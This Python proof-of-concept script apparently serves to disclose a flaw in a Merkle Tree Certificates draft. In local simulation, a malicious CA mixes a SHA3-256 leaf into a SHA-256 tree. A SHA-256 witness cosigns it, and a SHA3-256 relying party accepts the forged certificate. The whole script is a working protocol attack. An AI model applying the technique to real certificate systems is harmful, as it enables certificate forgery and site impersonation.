#!/usr/bin/env python3
"""PoC 06: Cross-Hash Witness Confusion (SHA-256 Witness vs SHA3-256 RP, Sec 5.3.1).

Demonstrates that because `CosignedSubtree` (Section 5.3.1) omits the log's hash
algorithm identifier and both SHA-256 and SHA3-256 produce 32-byte digests:
- A consistency-only Witness configured with SHA-256 accepts a malicious CA's tree
  whose interior nodes use SHA-256 while leaf k stores `L_k = SHA3-256(0x00 || evil_entry)`.
- The SHA-256 Witness verifies the SHA-256 consistency proof and cosigns `[k, k+1)`
  with `subtree_hash = L_k`.
- A Relying Party configured with SHA3-256 receives a standalone cert with
  `start = k, end = k+1` and an EMPTY `inclusion_proof = []` (hashing zero interior
  nodes), computes `SHA3-256(0x00 || evil_entry) == L_k`, verifies both real Ed25519
  signatures, and ACCEPTS the certificate!
"""

from __future__ import annotations

import sys

from der_x509 import LeafCertTemplate
from ed25519_pure import Ed25519KeyPair
from mtc09 import (
    CosignerKey,
    LocalCA,
    LocalPushWitness,
    LocalRelyingParty,
    MTCLogEntry,
    MTCProof,
    TrustAnchorID,
    hash_leaf,
    sha256_hash,
    sha3_256_hash,
)


def run() -> dict:
    now = 1_796_000_000
    ca_id = TrustAnchorID.parse("32473.6")
    w_id = TrustAnchorID.parse("32473.601")

    ca_kp = Ed25519KeyPair.deterministic("poc06-ca")
    w_kp = Ed25519KeyPair.deterministic("poc06-w1")

    # Malicious CA maintains interior tree with SHA-256 to satisfy the SHA-256 Witness
    ca = LocalCA(ca_id, ca_kp, hash_fn=sha256_hash)
    w_key = CosignerKey(w_id, w_kp, role="witness")
    sha256_witness = LocalPushWitness(
        w_key, {ca_id.to_bytes(): ca_kp.public_key}, hash_fn=sha256_hash
    )

    # Seed 4 normal SHA-256 leaves and sync Witness to size=4
    for i in range(4):
        tpl = LeafCertTemplate(
            ca_id.to_bytes(),
            Ed25519KeyPair.deterministic(f"poc06-init-{i}").public_key,
            [f"normal-{i}.example"],
            now - 60,
            now + 7 * 86400,
        )
        ca.append_leaf_cert(tpl)
    log1 = ca.get_log(1)
    cp4 = ca.sign_checkpoint(now)
    ok, _, _ = sha256_witness.push_checkpoint(
        ca_id, 1, 4, cp4.root_hash, [], cp4.ca_signature, now, now
    )
    assert ok

    # At index k=4, malicious CA computes leaf hash with SHA3-256 (32 bytes)
    # and splices that opaque 32-byte digest into the SHA-256 interior Merkle tree!
    k = 4
    evil_tpl = LeafCertTemplate(
        ca_id.to_bytes(),
        Ed25519KeyPair.deterministic("poc06-evil").public_key,
        ["cross-hash.example"],
        now - 60,
        now + 7 * 86400,
    )
    evil_entry = MTCLogEntry.tbs_cert_entry(
        evil_tpl.encode_tbs_log_entry_contents(sha3_256_hash)
    ).encode()
    l_k_sha3 = hash_leaf(evil_entry, hash_fn=sha3_256_hash)
    assert len(l_k_sha3) == 32

    log1.tree.append_prehashed_leaf(l_k_sha3, raw_entry=evil_entry)
    assert log1.size == 5
    cp5 = ca.sign_checkpoint(now + 1)
    cproof_4_to_5 = log1.tree.consistency_proof(5, 0, 4)

    # SHA-256 Witness verifies SHA-256 consistency proof 4 -> 5 and cosigns [4, 5)
    ok, msg, _ = sha256_witness.push_checkpoint(
        ca_id, 1, 5, cp5.root_hash, cproof_4_to_5, cp5.ca_signature, now + 1, now + 1
    )
    assert ok, msg
    st_cproof = log1.tree.consistency_proof(5, k, k + 1)
    ok, msg, w_sig = sha256_witness.cosign_subtree(ca_id, 1, k, k + 1, l_k_sha3, st_cproof)
    assert ok and w_sig is not None, msg
    ca_sig = ca.cosigner.sign_subtree(log1.log_id, k, k + 1, l_k_sha3, timestamp=0)

    # Construct standalone cert with [k, k+1) and EMPTY inclusion_proof (0 interior hashes!)
    proof = MTCProof.build(start=k, end=k + 1, inclusion_proof=[], signatures=[ca_sig, w_sig])
    evil_cert_der = evil_tpl.encode_x509_certificate((1 << 48) | k, proof.encode())

    # SHA3-256 RP verifies the standalone cert -> ACCEPTS despite SHA-256 Witness!
    sha3_rp = LocalRelyingParty(
        ca_id,
        ca_kp.public_key,
        {w_key.id_bytes: (w_id, w_key.public_key)},
        quorum_threshold=1,
        hash_fn=sha3_256_hash,
    )
    res_sha3 = sha3_rp.verify_certificate(evil_cert_der, now=now + 2)
    assert res_sha3.ok and res_sha3.dns_names == ["cross-hash.example"]

    # Meanwhile a SHA-256 RP rejects the exact same certificate (hash mismatch on leaf)
    sha256_rp = LocalRelyingParty(
        ca_id,
        ca_kp.public_key,
        {w_key.id_bytes: (w_id, w_key.public_key)},
        quorum_threshold=1,
        hash_fn=sha256_hash,
    )
    res_sha256 = sha256_rp.verify_certificate(evil_cert_der, now=now + 2)
    assert not res_sha256.ok

    return {
        "poc": "PoC 06: Cross-Hash Witness Confusion (SHA-256 vs SHA3-256)",
        "leaf_hash_sha3_256": l_k_sha3.hex()[:16] + "..",
        "inclusion_proof_hashes": len(proof.inclusion_proof),
        "sha256_witness_cosigned": ok,
        "sha3_256_rp_accepts": res_sha3.ok,
        "sha256_rp_rejects": not res_sha256.ok,
    }


def main() -> int:
    res = run()
    print(f"[PASS] {res['poc']}")
    for k, v in res.items():
        if k != "poc":
            print(f"  {k}: {v}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
